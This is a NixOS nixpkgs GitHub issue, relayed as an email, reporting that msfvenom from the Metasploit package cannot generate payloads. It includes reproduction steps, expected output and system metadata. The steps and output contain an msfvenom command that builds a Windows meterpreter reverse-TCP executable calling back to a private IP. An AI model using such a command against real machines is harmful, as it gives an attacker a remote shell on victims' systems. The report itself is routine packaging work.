From: "ca5ua1" <ca5ua1@users.noreply.github.com>
To: nixpkgs@nixlore.dev
Subject: Metasploit: msfvenom - Error: unloadable payload
Date: Thu, 21 Sep 2023 00:15:52 +0000
Message-ID: <256419@nixpkgs.nixlore.dev>
List-Id: <nixpkgs.nixlore.dev>
X-GitHub-URL: https://github.com/NixOS/nixpkgs/issues/256419
X-GitHub-Login: ca5ua1
MIME-Version: 1.0
Content-Type: text/plain; charset=UTF-8
Content-Transfer-Encoding: 8bit

### Describe the bug
Can't generate any payload in msfvenom.

### Steps To Reproduce
Steps to reproduce the behavior:
1. `nix-shell -p metasploit`
2. `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.15.62 -f exe -o payload.exe` or use any other payload

### Expected behavior
```
┌──(root㉿kali)-[/home/casual/impacket/examples]
└─# msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.15.62 -f exe -o payload.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 510 bytes
Final size of exe file: 7168 bytes
Saved as: payload.exe

```
### Notify maintainers
@makefu @fabaff

### Metadata
```console
[user@system:~]$ nix-shell -p nix-info --run "nix-info -m"
 - system: `"x86_64-linux"`
 - host os: `Linux 6.5.2-zen1, NixOS, 23.11 (Tapir), 23.11.20230908.db9208a`
 - multi-user?: `yes`
 - sandbox: `yes`
 - version: `nix-env (Nix) 2.17.0`
 - channels(root): `"nixos-23.05, nixpkgs"`
 - channels(casual): `""`
 - nixpkgs: `/nix/var/nix/profiles/per-user/root/channels/nixos`

```

---
GitHub: https://github.com/NixOS/nixpkgs/issues/256419
